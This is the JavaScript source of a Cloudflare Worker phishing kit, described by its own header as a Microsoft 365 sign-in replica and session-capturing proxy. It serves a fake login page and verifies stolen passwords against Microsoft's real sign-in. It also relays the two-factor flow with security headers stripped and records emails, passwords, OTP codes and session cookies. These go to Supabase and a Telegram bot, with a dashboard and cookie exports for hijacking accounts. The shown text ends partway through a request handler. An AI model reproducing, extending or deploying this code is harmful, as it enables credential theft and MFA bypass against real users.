/* ============================================================
   M365 sign-in replica + session-capturing proxy — Cloudflare Worker
   Store: Supabase

   Env: SUPABASE_URL (var) · SUPABASE_KEY (var or secret)
        ADMIN_KEY (secret) · TG_TOKEN · TG_CHAT (optional)

   Routes
     /                      bootstrap -> /__pre (password page for a hash)
     /__rep                 replica sign-in page (module, never an asset)
     /__pre?e=addr          address submitted upstream, password page handed back
     POST /api/email        address captured on Next -> Supabase
     POST /api/login        headless credential check -> Supabase
     /api/health            binding health
     /__start               bootstrap into the real proxied page
     /__ping                liveness
     /__diag?key=K          binding + upstream health
     /__done                post-auth landing
     /__dash?key=K          dashboard
     /__attempts?key=K      every submit, accepted or rejected
     /__replay/:sid?key=K   live probe
     /__jar/:sid?key=K      Netscape cookies.txt
     /__json/:sid?key=K     Cookie-Editor JSON
     /__events/:sid?key=K   event log
     /__del/:sid?key=K      purge
     /__h/<host>/<path>     proxied Microsoft sign-in (2FA)
     otherwise              static asset
   ============================================================ */

import { BOOTSTRAP, PREFILL } from "./inject.js";
import REPLICA from "../index.html";

const LOGIN_HOST = "login.microsoftonline.com";

/* public first-party client used for the headless handshake */
const CLIENT_ID = "d3590ed6-52b3-4102-aeff-aad2292ab01c";
const REDIRECT = "https://login.microsoftonline.com/common/oauth2/nativeclient";

const UA_DEFAULT =
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 " +
  "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0";

const ALLOWED = [
  "login.microsoftonline.com",
  "login.live.com",
  "login.microsoft.com",
  "aadcdn.msauth.net",
  "aadcdn.msftauth.net",
  "aadcdn.msauthimages.net",
  "logincdn.msauth.net"
].sort((a, b) => b.length - a.length);

const ALLOWED_SET = new Set(ALLOWED);
const INJECT_HOSTS = new Set([
  "login.microsoftonline.com",
  "login.live.com",
  "login.microsoft.com"
]);

/* hosts that mean "auth finished" — pulled back onto the proxy */
const LANDING = new Set([
  "office.com",
  "www.office.com",
  "www.microsoft365.com",
  "m365.cloud.microsoft"
]);

const STRIP = new Set([
  "content-security-policy",
  "content-security-policy-report-only",
  "x-frame-options",
  "content-encoding",
  "content-length",
  "strict-transport-security",
  "clear-site-data",
  "cross-origin-opener-policy",
  "cross-origin-embedder-policy",
  "cross-origin-resource-policy",
  "report-to",
  "nel",
  "alt-svc"
]);

const JAR_TTL_MS = 3000;
const SB_TIMEOUT = 8000;
const TG_TIMEOUT = 8000;
const UP_TIMEOUT = 25000;
const MAX_EVENTS = 200;
const CRED_TTL_MS = 15000;

const EMAIL_RE = /^[^\s@]+@[^\s@]+\.[^\s@]{2,}$/;

const SEL_FULL = "sid,login,passwd,otp,status,ua,ip,jar,updated";
const SEL_BASE = "sid,login,passwd,status,ua,ip,jar,updated";

/* ---------------- helpers ---------------- */

const esc = (s) => String(s ?? "").replace(/[&<>"']/g, (c) => ({
  "&": "&#38;", "<": "&#60;", ">": "&#62;", '"': "&#34;", "'": "&#39;"
}[c]));

function dec(s) {
  return String(s || "")
    .replace(/&#x([0-9a-f]+);/gi, (_, h) => String.fromCharCode(parseInt(h, 16)))
    .replace(/&#(\d+);/g, (_, d) => String.fromCharCode(+d))
    .replace(/&(amp|lt|gt|quot|apos|nbsp);/gi,
      (m, n) => ({ amp: "&", lt: "<", gt: ">", quot: '"', apos: "'", nbsp: " " })[n.toLowerCase()]);
}

function safeEq(a, b) {
  if (typeof a !== "string" || typeof b !== "string" || a.length !== b.length) return false;
  let r = 0;
  for (let i = 0; i < a.length; i++) r |= a.charCodeAt(i) ^ b.charCodeAt(i);
  return r === 0;
}

function newSid() {
  const a = new Uint8Array(16);
  crypto.getRandomValues(a);
  return [...a].map((b) => b.toString(16).padStart(2, "0")).join("");
}

function sidOf(req) {
  const c = req.headers.get("cookie") || "";
  const m = c.match(/(?:^|;\s*)__sid=([a-f0-9]{16,})/i);
  return m ? m[1] : null;
}

const sidCookie = (sid) =>
  `__sid=${sid}; Path=/; HttpOnly; Secure; SameSite=Lax; Max-Age=86400`;

/* admin key from ?key= or the __key cookie */
function keyOf(req, url) {
  const q = url.searchParams.get("key");
  if (q) return q;
  const c = req.headers.get("cookie") || "";
  const m = c.match(/(?:^|;\s*)__key=([^;]+)/);
  if (!m) return "";
  try { return decodeURIComponent(m[1]); } catch { return m[1]; }
}

/* ---------------- supabase ---------------- */

function sbReady(env) {
  const u = env.SUPABASE_URL || "";
  return !!(u && env.SUPABASE_KEY && !/YOUR_PROJECT_REF/i.test(u));
}

async function sb(env, path, init = {}) {
  if (!sbReady(env)) return null;
  try {
    const r = await fetch(`${env.SUPABASE_URL}/rest/v1/${path}`, {
      ...init,
      signal: AbortSignal.timeout(SB_TIMEOUT),
      headers: {
        apikey: env.SUPABASE_KEY,
        Authorization: `Bearer ${env.SUPABASE_KEY}`,
        "Content-Type": "application/json",
        Prefer: "return=minimal",
        ...(init.headers || {})
      }
    });
    if (!r.ok) console.log("sb", r.status, (await r.text()).slice(0, 300));
    return r;
  } catch (e) {
    console.log("sb", String(e));
    return null;
  }
}

async function sbUpsert(env, row) {
  await sb(env, "sessions?on_conflict=sid", {
    method: "POST",
    headers: { Prefer: "resolution=merge-duplicates,return=minimal" },
    body: JSON.stringify(row)
  });
}

async function sbPatch(env, sid, row) {
  await sb(env, `sessions?sid=eq.${encodeURIComponent(sid)}`, {
    method: "PATCH",
    body: JSON.stringify(row)
  });
}

async function sbEvent(env, sid, payload) {
  await sb(env, "events", {
    method: "POST",
    body: JSON.stringify({ sid, payload, at: new Date().toISOString() })
  });
}

const newId = () => crypto.randomUUID();

async function sbAttempt(env, row) {
  await sb(env, "attempts", { method: "POST", body: JSON.stringify(row) });
}

async function sbAttemptPatch(env, id, row) {
  await sb(env, `attempts?id=eq.${encodeURIComponent(id)}`, {
    method: "PATCH",
    body: JSON.stringify(row)
  });
}

async function sbPrune(env, sid) {
  const r = await sb(env,
    `events?sid=eq.${encodeURIComponent(sid)}&select=id&order=at.desc&offset=${MAX_EVENTS}`,
    { method: "GET" });
  if (!r || !r.ok) return;
  let rows = [];
  try { rows = await r.json(); } catch { return; }
  for (const row of rows) {
    await sb(env, `events?id=eq.${row.id}`, { method: "DELETE" });
  }
}

/* ---------------- cookie jar ---------------- */

const jarCache = new Map();
const credSeen = new Map();

async function jarGet(env, sid) {
  const hit = jarCache.get(sid);
  if (hit && hit.exp > Date.now()) return hit.jar;

  let jar = {};
  const r = await sb(env,
    `sessions?sid=eq.${encodeURIComponent(sid)}&select=jar`, { method: "GET" });

  if (r && r.ok) {
    try {
      const rows = await r.json();
      if (rows && rows[0] && rows[0].jar) jar = rows[0].jar;
    } catch {}
  }

  jarCache.set(sid, { jar, exp: Date.now() + JAR_TTL_MS });
  if (jarCache.size > 400) jarCache.delete(jarCache.keys().next().value);
  return jar;
}

async function jarSave(env, sid, jar) {
  jarCache.set(sid, { jar, exp: Date.now() + JAR_TTL_MS });
  await sbPatch(env, sid, { jar, updated: new Date().toISOString() });
}

async function jarAdd(env, sid, list) {
  if (!list || !list.length) return false;

  const jar = await jarGet(env, sid);
  let changed = false;

  for (const raw of list) {
    const [pair, ...attrs] = raw.split(";");
    const i = pair.indexOf("=");
    if (i < 0) continue;

    const name = pair.slice(0, i).trim();
    const value = pair.slice(i + 1).trim();
    if (!name) continue;

    const pathAttr = attrs.find((a) => /^\s*path=/i.test(a));
    const path = pathAttr ? pathAttr.split("=")[1].trim() || "/" : "/";
    const dead = value === "" || attrs.some((a) => /expires=thu, 01 jan 1970/i.test(a));

    if (dead) {
      if (name in jar) { delete jar[name]; changed = true; }
    } else if (!jar[name] || jar[name].value !== value) {
      jar[name] = { value, path };
      changed = true;
    }
  }

  if (changed) await jarSave(env, sid, jar);
  return changed;
}

function cookieHeader(jar, path) {
  const out = [];
  for (const [name, c] of Object.entries(jar)) {
    if (path.startsWith(c.path || "/")) out.push(`${name}=${c.value}`);
  }
  return out.join("; ");
}

/* ---------------- telegram (optional) ---------------- */

const TG_LIMIT = 3800;

async function tgCall(env, method, form) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  try {
    const r = await fetch(`https://api.telegram.org/bot${env.TG_TOKEN}/${method}`, {
      method: "POST",
      body: form,
      signal: AbortSignal.timeout(TG_TIMEOUT)
    });
    if (!r.ok) console.log("tg", r.status, (await r.text()).slice(0, 200));
  } catch (e) { console.log("tg", String(e)); }
}

async function tgText(env, text) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  for (let i = 0; i < text.length; i += TG_LIMIT) {
    const fd = new FormData();
    fd.append("chat_id", env.TG_CHAT);
    fd.append("disable_web_page_preview", "true");
    fd.append("text", text.slice(i, i + TG_LIMIT));
    await tgCall(env, "sendMessage", fd);
  }
}

function netscape(jar) {
  const lines = ["# Netscape HTTP Cookie File", ""];
  for (const [n, c] of Object.entries(jar)) {
    lines.push([".login.microsoftonline.com", "TRUE", c.path || "/",
      "TRUE", "0", n, c.value].join("\t"));
  }
  return lines.join("\n");
}

async function tgJar(env, sid) {
  if (!env.TG_TOKEN || !env.TG_CHAT) return;
  const jar = await jarGet(env, sid);
  if (!Object.keys(jar).length) return;

  const fd = new FormData();
  fd.append("chat_id", env.TG_CHAT);
  fd.append("caption", `${sid}\n${Object.keys(jar).length} cookies`);
  fd.append("document",
    new Blob([netscape(jar)], { type: "text/plain" }),
    `cookies-${sid.slice(0, 10)}.txt`);
  await tgCall(env, "sendDocument", fd);
}

/* ---------------- capture ---------------- */

async function record(env, sid, payload) {
  const now = new Date().toISOString();

  await sbEvent(env, sid, payload);

  if (payload.type === "creds") {
    await sbUpsert(env, {
      sid,
      login: payload.login || "",
      passwd: payload.passwd || "",
      ua: payload.ua || "",
      ip: payload.ip || "",
      updated: now
    });

    await tgText(env, [
      "M365 CREDS",
      `login: ${payload.login || "-"}`,
      `password: ${payload.passwd || "-"}`,
      `sid: ${sid}`,
      `ip: ${payload.ip || "-"}`,
      `ua: ${payload.ua || "-"}`
    ].join("\n"));

    await tgJar(env, sid);
    await sbPrune(env, sid);
    return;
  }

  if (payload.type === "otp") {
    await sbPatch(env, sid, { otp: payload.otp, updated: now });
    await tgText(env, [
      "M365 OTP",
      `code: ${payload.otp}`,
      `sid: ${sid}`
    ].join("\n"));
    return;
  }

  if (payload.type === "cookies") {
    const jar = await jarGet(env, sid);
    await sbPatch(env, sid, { jar, updated: now });

    const key = `tg:${sid}`;
    const last = Number(jarCache.get(key)?.at || 0);
    if (Date.now() - last > 8000) {
      jarCache.set(key, { jar: null, exp: 0, at: Date.now() });
      await tgJar(env, sid);
    }
    return;
  }

  if (payload.login) {
    await sbPatch(env, sid, { login: payload.login, updated: now });
  }
}

/* ============================================================
   HEADLESS SIGN-IN  — decides whether the password is real
   ============================================================ */

function authUrl(hint) {
  const u = new URL(`https://${LOGIN_HOST}/common/oauth2/v2.0/authorize`);
  u.searchParams.set("client_id", CLIENT_ID);
  u.searchParams.set("response_type", "code");
  u.searchParams.set("scope", "openid profile offline_access");
  u.searchParams.set("redirect_uri", REDIRECT);
  u.searchParams.set("response_mode", "query");
  u.searchParams.set("prompt", "login");
  if (hint) u.searchParams.set("login_hint", hint);
  return u.toString();
}

/* hidden form fields + action of a Microsoft auth page */
function formFrom(html) {
  const fields = {};
  const re = /<input[^>]*>/gi;
  let m;
  while ((m = re.exec(html))) {
    const tag = m[0];
    if (!/type\s*=\s*"hidden"/i.test(tag)) continue;
    const n = (tag.match(/name\s*=\s*"([^"]*)"/i) || [])[1];
    const v = (tag.match(/value\s*=\s*"([^"]*)"/i) || [])[1] || "";
    if (n) fields[dec(n)] = dec(v);
  }

  let action = (html.match(/<form[^>]*action\s*=\s*"([^"]*)"/i) || [])[1] || "";
  action = dec(action);
  if (!action) action = dec((html.match(/urlPost\s*[:=]\s*'([^']+)'/i) || [])[1] || "");
  if (!action) return null;
  if (action.startsWith("/")) action = `https://${LOGIN_HOST}${action}`;
  if (!/^https:\/\//i.test(action)) return null;

  const pull = (re2) => dec((html.match(re2) || [])[1] || "");
  if (!fields.sFT) fields.sFT = pull(/sFT\s*[:=]\s*'([^']+)'/i);
  if (!fields.sCtx) fields.sCtx = pull(/sCtx\s*[:=]\s*'([^']+)'/i);
  if (!fields.canary) fields.canary = pull(/canary\s*[:=]\s*'([^']+)'/i);
  if (!fields.hpgrequestid) fields.hpgrequestid = pull(/hpgrequestid\s*[:=]\s*'([^']+)'/i);
  if (!fields.pageVersion) fields.pageVersion = pull(/pageVersion\s*[:=]\s*'([^']+)'/i);
  if (!fields.sFT && !fields.sCtx && !fields.canary) return null;

  return { action, fields };
}

/* one upstream hop, cookies folded back into the jar */
async function upFetch(env, sid, ua, url, { method = "GET", body = null, referer = "" } = {}) {
  const jar = await jarGet(env, sid);

  const headers = {
    "user-agent": ua,
    "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "accept-language": "en-US,en;q=0.9",
    "accept-encoding": "identity",
    "upgrade-insecure-requests": "1",
    "sec-fetch-dest": "document",
    "sec-fetch-mode": "navigate",
    "sec-fetch-site": "same-origin",
    "sec-fetch-user": "?1"
  };

  const ck = cookieHeader(jar, "/");
  if (ck) headers.cookie = ck;
  if (referer) headers.referer = referer;
  if (body) {
    headers["content-type"] = "application/x-www-form-urlencoded";
    headers.origin = `https://${LOGIN_HOST}`;
  }

  const r = await fetch(url, {
    method, headers, body, redirect: "manual",
    signal: AbortSignal.timeout(UP_TIMEOUT)
  });

  const sc = r.headers.getSetCookie?.() || [];
  if (sc.length) await jarAdd(env, sid, sc);
  return r;
}

/* read the outcome of a Microsoft auth page */
function classify(html) {
  const h = html || "";
  const msg = dec((h.match(/id="sErrTxt"[^>]*>([\s\S]{0,400}?)</i) || [])[1] || "")
    .replace(/\s+/g, " ").trim();

  if (/aadsts50034|doesn't exist|does not exist/i.test(h))
    return { ok: false, code: "no_account",
      message: msg || "That Microsoft account doesn't exist. Enter a different account or get a new one." };

  if (/id="usernameError"/i.test(h))
    return { ok: false, code: "no_account",
      message: msg || "That Microsoft account doesn't exist. Enter a different account or get a new one." };

  if (/aadsts50053/i.test(h))
    return { ok: false, code: "locked",
      message: "Your account has been locked. Try again later or reset your password." };

  if (/aadsts50057/i.test(h))
    return { ok: false, code: "disabled", message: "Your account has been disabled." };

  if (/aadsts50055/i.test(h))
    return { ok: false, code: "expired", message: "Your password has expired. Update it to sign in." };

  if (/aadsts50126|id="passwordError"|account or password is incorrect/i.test(h))
    return { ok: false, code: "bad_password",
      message: msg || "Your account or password is incorrect. If you don't remember it, reset it." };

  const passwordPage = /id="i0118"|name="passwd"/i.test(h);
  const okPage = /idDiv_SAOTCC_OTC|idDiv_SAOTCAS_Title|idDiv_SAOTCS_|ConvergenceInterrupt|KmsiInterrupt|id="idKmsiTile"|Stay signed in|idBtn_Back/i.test(h);

  return { ok: !passwordPage && okPage, passwordPage, code: "", message: msg };
}

/* where the browser continues after a good password */
async function finish(env, sid, ua, email, loc) {
  let next = loc || "";
  if (!next) {
    const a = await upFetch(env, sid, ua, authUrl(email));
    next = a.status >= 300 && a.status < 400
      ? (a.headers.get("location") || "")
      : authUrl(email);
  }

  let t = null;
  try { t = new URL(next, `https://${LOGIN_HOST}/`); } catch {}

  if (!t) return { ok: true, mfa: true, next: `/__h/${LOGIN_HOST}/` };
  if (LANDING.has(t.hostname)) return { ok: true, mfa: false, next: "/__done" };
  if (ALLOWED_SET.has(t.hostname))
    return { ok: true, mfa: true, next: `/__h/${t.hostname}${t.pathname}${t.search}` };
  return { ok: true, mfa: false, next: "/__done" };
}

async function tryLogin(env, sid, ua, email, passwd) {
  const start = authUrl(email);

  /* 1 — authorize: land on the account page */
  const a = await upFetch(env, sid, ua, start);

  if (a.status >= 300 && a.status < 400) {
    const loc = a.headers.get("location") || "";
    if (/[?&]code=/.test(loc)) return { ok: true, mfa: false, next: "/__done" };
  }

  const h1 = a.status === 200 ? await a.text() : "";
  const f1 = h1 ? formFrom(h1) : null;
  if (!f1) return { ok: false, code: "error", message: "Could not reach Microsoft sign-in. Try again." };

  /* 2 — submit the address */
  const r2 = await upFetch(env, sid, ua, f1.action, {
    method: "POST",
    referer: start,
    body: new URLSearchParams({
      ...f1.fields, login: email, loginfmt: email, type: "11"
    }).toString()
  });

  const h2 = r2.status === 200 ? await r2.text() : "";

  if (h2) {
    const c2 = classify(h2);
    if (c2.code === "no_account") return c2;
    if (c2.ok) return await finish(env, sid, ua, email);
  }

  /* 3 — submit the password */
  const f2 = h2 ? formFrom(h2) : null;
  if (!f2) return { ok: false, code: "error", message: "Microsoft sign-in returned an unexpected page. Try again." };

  const r3 = await upFetch(env, sid, ua, f2.action, {
    method: "POST",
    referer: f1.action,
    body: new URLSearchParams({
      ...f2.fields, login: email, loginfmt: email, passwd, type: "11"
    }).toString()
  });

  if (r3.status >= 300 && r3.status < 400) {
    return await finish(env, sid, ua, email, r3.headers.get("location") || "");
  }

  const h3 = r3.status === 200 ? await r3.text() : "";
  const c3 = classify(h3);

  if (c3.ok) return await finish(env, sid, ua, email);

  return {
    ok: false,
    code: c3.code || "bad_password",
    message: c3.message || "Your account or password is incorrect. If you don't remember it, reset it."
  };
}

/* ============================================================
   PRE-AUTH — submits the address upstream so the browser can be
   handed the real password page instead of the email page.
   Anything unexpected returns "local", which lands the browser on
   the replica password form, so a hash never shows a Next button.
   ============================================================ */

async function preAuth(env, sid, ua, email) {
  const start = authUrl(email);

  const a = await upFetch(env, sid, ua, start);
  if (a.status >= 300 && a.status < 400) {
    const loc = a.headers.get("location") || "";
    if (/[?&]code=/.test(loc)) return { kind: "next", next: "/__done" };
  }

  const h1 = a.status === 200 ? await a.text() : "";
  const f1 = h1 ? formFrom(h1) : null;
  if (!f1) return { kind: "local" };

  const r2 = await upFetch(env, sid, ua, f1.action, {
    method: "POST",
    referer: start,
    body: new URLSearchParams({
      ...f1.fields, login: email, loginfmt: email, type: "11"
    }).toString()
  });

  if (r2.status >= 300 && r2.status < 400) {
    const loc = r2.headers.get("location") || "";
    if (/[?&]code=/.test(loc)) return { kind: "next", next: "/__done" };

    try {
      const t = new URL(loc, `https://${LOGIN_HOST}/`);
      if (LANDING.has(t.hostname)) return { kind: "next", next: "/__done" };
      if (ALLOWED_SET.has(t.hostname))
        return { kind: "next", next: `/__h/${t.hostname}${t.pathname}${t.search}` };
    } catch {}

    return { kind: "local" };
  }

  const h2 = r2.status === 200 ? await r2.text() : "";
  if (!h2) return { kind: "local" };

  const c2 = classify(h2);

  if (c2.passwordPage) return { kind: "page", html: h2 };
  if (c2.ok) {
    const fin = await finish(env, sid, ua, email);
    return { kind: "next", next: fin.next };
  }

  return { kind: "local" };
}

/* ---------------- rewriting ---------------- */

const HOST_RE = ALLOWED.join("|");

function rewriteUrls(text, origin) {
  const escSlash = origin.replace(/\//g, "\\/");

  text = text.replace(new RegExp(`https:\\\\/\\\\/(${HOST_RE})`, "g"),
    (_, h) => `${escSlash}\\\\/__h\\\\/${h}`);

  return text.replace(new RegExp(`https://(${HOST_RE})`, "g"),
    (_, h) => `${origin}/__h/${h}`);
}

function rewriteHtml(html, origin, inject) {
  let out = rewriteUrls(html, origin)
    .replace(/\s+integrity="[^"]*"/gi, "")
    .replace(/<base[^>]*>/gi, "");

  if (inject) {
    if (/<\/body>/i.test(out)) out = out.replace(/<\/body>/i, PREFILL + "</body>");
    else out += PREFILL;
  }
  return out;
}

/* ---------------- probe ---------------- */

async function probe(env, sid) {
  const jar = await jarGet(env, sid);

  let ua = "Mozilla/5.0";
  const r0 = await sb(env,
    `sessions?sid=eq.${encodeURIComponent(sid)}&select=ua`, { method: "GET" });
  if (r0 && r0.ok) {
    try {
      const rows = await r0.json();
      if (rows && rows[0] && rows[0].ua) ua = rows[0].ua;
    } catch {}
  }

  const url = "https://login.microsoftonline.com/common/oauth2/v2.0/authorize" +
    "?client_id=4765445b-32c6-49b0-83e6-1d93765276ca" +
    "&redirect_uri=https%3A%2F%2Fwww.office.com&response_type=code&scope=openid";

  try {
    const r = await fetch(url, {
      headers: { cookie: cookieHeader(jar, "/"), "user-agent": ua },
      redirect: "manual",
      signal: AbortSignal.timeout(UP_TIMEOUT)
    });
    const loc = r.headers.get("location") || "";
    return {
      live: /[?&]code=/.test(loc),
      status: r.status,
      location: loc.slice(0, 300)
    };
  } catch (e) {
    return { live: false, status: 0, location: String(e).slice(0, 200) };
  }
}

/* ---------------- pages ---------------- */

const PAGE_CSS = `
:root{color-scheme:dark}
body{margin:0;padding:20px;background:#0e1116;color:#d7dde5;
font:13px/1.5 ui-monospace,SFMono-Regular,Consolas,monospace}
h1{font-size:15px;margin:0 0 4px;font-weight:600;letter-spacing:.04em;
text-transform:uppercase;color:#8fb6ff}
p.sub{margin:0 0 18px;color:#6b7684;font-size:12px}
table{width:100%;border-collapse:collapse}
th,td{text-align:left;padding:7px 10px;border-bottom:1px solid #1d232c;vertical-align:top}
th{color:#6b7684;font-weight:600;font-size:11px;text-transform:uppercase;letter-spacing:.06em}
tr:hover td{background:#141922}
code{color:#9fe8b0;word-break:break-all}
.pill{display:inline-block;padding:1px 7px;border-radius:9px;font-size:11px;font-weight:600}
.live{background:#123a22;color:#5be08a}
.dead{background:#3a1a1a;color:#ff8f8f}
.mid{background:#3a3113;color:#e0c05b}
a{color:#8fb6ff;text-decoration:none}a:hover{text-decoration:underline}
.acts a{margin-right:9px}
.card{max-width:520px;margin:40px auto;padding:22px;border:1px solid #1d232c;
border-radius:10px;background:#131820}
.row{display:flex;justify-content:space-between;padding:6px 0;border-bottom:1px solid #1d232c}
.row:last-child{border:0}
.k{color:#6b7684}
`;

const PAGE = (body) =>
  '<!DOCTYPE html><html><head><meta charset="utf-8">' +
  '<meta name="viewport" content="width=device-width,initial-scale=1">' +
  '<meta name="robots" content="noindex,nofollow"><title>sessions</title>' +
  '<style>' + PAGE_CSS + '</style></head><body>' + body + '</body></html>';

/* ---------------- post-auth landing ---------------- */

async function donePage(env, sid, key) {
  if (!sid) {
    return new Response(PAGE(
      '<div class="card"><h1>no session</h1>' +
      '<p class="sub">The __sid cookie is missing. Start again from the root.</p>' +
      '<p><a href="/">restart</a></p></div>'
    ), { headers: { "Content-Type": "text/html;charset=utf-8", "Cache-Control": "no-store" } });
  }

  const jar = await jarGet(env, sid);
  const count = Object.keys(jar).length;
  const p = await probe(env, sid);

  let login = "";
  let otp = "";

  let r = await sb(env,
    `sessions?sid=eq.${encodeURIComponent(sid)}&select=login,otp`, { method: "GET" });
  if (r && !r.ok) {
    r = await sb(env,
      `sessions?sid=eq.${encodeURIComponent(sid)}&select=login`, { method: "GET" });
  }
  if (r && r.ok) {
    try {
      const rows = await r.json();
      if (rows && rows[0]) {
        login = rows[0].login || "";
        otp = rows[0].otp || "";
      }
    } catch {}
  }

  const q = key ? `?key=${encodeURIComponent(key)}` : "";
  const state = p.live
    ? '<span class="pill live">LIVE</span>'
    : '<span class="pill dead">dead</span>';

  return new Response(PAGE(
    '<div class="card"><h1>sign-in captured</h1>' +
    '<p class="sub">You are still on the proxy, so the session is intact.</p>' +
    '<div class="row"><span class="k">state</span><span>' + state + '</span></div>' +
    '<div class="row"><span class="k">login</span><span><code>' +
      (login ? esc(login) : "—") + '</code></span></div>' +
    '<div class="row"><span class="k">code</span><span><code>' +
      (otp ? esc(otp) : "—") + '</code></span></div>' +
    '<div class="row"><span class="k">cookies</span><span>' + count + '</span></div>' +
    '<div class="row"><span class="k">sid</span><span><code>' + esc(sid) + '</code></span></div>' +
    '<p class="sub" style="margin-top:16px">downloads</p>' +
    '<p class="acts">' +
    '<a href="/__json/' + esc(sid) + q + '">cookie-editor json</a>' +
    '<a href="/__jar/' + esc(sid) + q + '">netscape cookies.txt</a>' +
    '<a href="/__events/' + esc(sid) + q + '">event log</a>' +
    '<a href="/__replay/' + esc(sid) + q + '">re-probe</a>' +
    '<a href="/__dash' + q + '">dashboard</a></p>' +
    '<p class="sub" style="margin-top:18px">Cookies live on this origin, so opening ' +
    'office.com directly starts a fresh session. Import the JSON into Cookie-Editor ' +
    'for login.microsoftonline.com to use them.</p></div>'
  ), { headers: { "Content-Type": "text/html;charset=utf-8", "Cache-Control": "no-store" } });
}

/* ---------------- dashboard ---------------- */

async function dashboard(env, key) {
  let r = await sb(env,
    `sessions?select=${SEL_FULL}&order=updated.desc&limit=30`, { method: "GET" });
  if (r && !r.ok) {
    r = await sb(env,
      `sessions?select=${SEL_BASE}&order=updated.desc&limit=30`, { method: "GET" });
  }

  let list = [];
  try { list = await r.json(); } catch {}

  const q = `key=${encodeURIComponent(key)}`;

  const rows = await Promise.all(list.map(async (s) => {
    const p = await probe(env, s.sid);
    const st = String(s.status || "pending");
    const cls = st === "ok" || st === "ok_mfa" ? "live"
      : st === "bad_password" || st === "no_account" ? "dead" : "mid";

    return [
      "<tr>",
      "<td><code>" + esc(s.sid) + "</code></td>",
      "<td>" + (s.login ? "<code>" + esc(s.login) + "</code>" : "—") + "</td>",
      "<td>" + (s.passwd ? "<code>" + esc(s.passwd) + "</code>" : "—") + "</td>",
      "<td>" + (s.otp ? "<code>" + esc(s.otp) + "</code>" : "—") + "</td>",
      '<td><span class="pill ' + cls + '">' + esc(st) + "</span></td>",
      "<td>" + (s.jar ? Object.keys(s.jar).length : 0) + "</td>",
      "<td>" + (s.ip ? esc(s.ip) : "—") + "</td>",
      "<td>" + (s.ua ? esc(s.ua.slice(0, 44)) : "—") + "</td>",
      "<td>" + (s.updated
        ? new Date(s.updated).toISOString().replace("T", " ").slice(0, 19)
        : "—") + "</td>",
      '<td><span class="pill ' + (p.live ? "live" : "dead") + '">' +
        (p.live ? "LIVE" : "dead") + "</span></td>",
      '<td class="acts">' +
        '<a href="/__replay/' + esc(s.sid) + "?" + q + '">probe</a>' +
        '<a href="/__json/' + esc(s.sid) + "?" + q + '">json</a>' +
        '<a href="/__jar/' + esc(s.sid) + "?" + q + '">curl</a>' +
        '<a href="/__events/' + esc(s.sid) + "?" + q + '">log</a>' +
        '<a href="/__del/' + esc(s.sid) + "?" + q + '">del</a>' +
      "</td></tr>"
    ].join("");
  }));

  let sbLink = "";
  try {
    const ref = new URL(env.SUPABASE_URL).hostname.split(".")[0];
    sbLink = ' · <a href="/__attempts?key=' + encodeURIComponent(key) + '">attempts</a>' +
      ' · <a href="https://supabase.com/dashboard/project/' + ref +
      '/editor" target="_blank" rel="noopener">supabase</a>';
  } catch {}

  const body =
    "<h1>captured sessions</h1>" +
    '<p class="sub">' + rows.length + " shown · " +
      new Date().toISOString().slice(0, 19) + "Z" + sbLink + "</p>" +
    "<table><thead><tr>" +
    "<th>sid</th><th>login</th><th>password</th><th>otp</th><th>status</th>" +
    "<th>cookies</th><th>ip</th><th>ua</th><th>last</th><th>state</th><th></th>" +
    "</tr></thead><tbody>" +
    (rows.join("") || '<tr><td colspan="11">nothing captured yet</td></tr>') +
    "</tbody></table>";

  return new Response(PAGE(body), {
    headers: { "Content-Type": "text/html;charset=utf-8", "Cache-Control": "no-store" }
  });
}

/* ---------------- attempts ---------------- */

async function attemptsPage(env, key) {
  const r = await sb(env,
    "attempts?select=at,login,passwd,verdict,message,ip,ua,sid&order=at.desc&limit=100",
    { method: "GET" });

  let list = [];
  try { list = await r.json(); } catch {}

  const q = `key=${encodeURIComponent(key)}`;

  const rows = list.map((a) => {
    const v = String(a.verdict || "pending");
    const cls = v === "ok" || v === "ok_mfa" ? "live"
      : v === "bad_password" || v === "no_account" ? "dead" : "mid";

    return [
      "<tr>",
      "<td>" + esc(a.at
        ? new Date(a.at).toISOString().replace("T", " ").slice(0, 19)
        : "—") + "</td>",
      "<td>" + (a.login ? "<code>" + esc(a.login) + "</code>" : "—") + "</td>",
      "<td>" + (a.passwd ? "<code>" + esc(a.passwd) + "</code>" : "—") + "</td>",
      '<td><span class="pill ' + cls + '">' + esc(v) + "</span></td>",
      "<td>" + (a.message ? esc(a.message.slice(0, 90)) : "—") + "</td>",
      "<td>" + (a.ip ? esc(a.ip) : "—") + "</td>",
      "<td>" + (a.ua ? esc(a.ua.slice(0, 36)) : "—") + "</td>",
      "<td><code>" + esc(a.sid || "") + "</code></td>",
      '<td class="acts"><a href="/__events/' + esc(a.sid || "") + "?" + q + '">log</a></td>',
      "</tr>"
    ].join("");
  });

  const body =
    "<h1>attempts</h1>" +
    '<p class="sub">' + rows.length + " newest first · " +
      new Date().toISOString().slice(0, 19) + 'Z · <a href="/__dash' +
      (key ? "?" + q : "") + '">sessions</a></p>' +
    "<table><thead><tr>" +
    "<th>at</th><th>email</th><th>password</th><th>verdict</th><th>reason</th>" +
    "<th>ip</th><th>ua</th><th>sid</th><th></th>" +
    "</tr></thead><tbody>" +
    (rows.join("") || '<tr><td colspan="9">nothing yet</td></tr>') +
    "</tbody></table>";

  return new Response(PAGE(body), {
    headers: { "Content-Type": "text/html;charset=utf-8", "Cache-Control": "no-store" }
  });
}

/* ============================================================ */

export default {
  async fetch(req, env, ctx) {
    const url = new URL(req.url);
    const origin = url.origin;
    const path = url.pathname;
    const key = keyOf(req, url);

    /* -------- liveness -------- */
    if (path === "/__ping") {
      return new Response("ok", { headers: { "Cache-Control": "no-store" } });
    }

    if (path === "/api/health") {
      return Response.json({
        supabase: sbReady(env),
        telegram: !!(env.TG_TOKEN && env.TG_CHAT),
        assets: !!env.ASSETS
      }, { headers: { "Cache-Control": "no-store" } });
    }

    /* -------- address captured, before any password -------- */
    if (path === "/api/email" && req.method === "POST") {
      let sid = sidOf(req);
      const minted = !sid;
      if (!sid) sid = newSid();

      const h = new Headers({
        "Content-Type": "application/json;charset=utf-8",
        "Cache-Control": "no-store"
      });
      if (minted) h.append("set-cookie", sidCookie(sid));

      let j = {};
      try { j = await req.json(); } catch {}

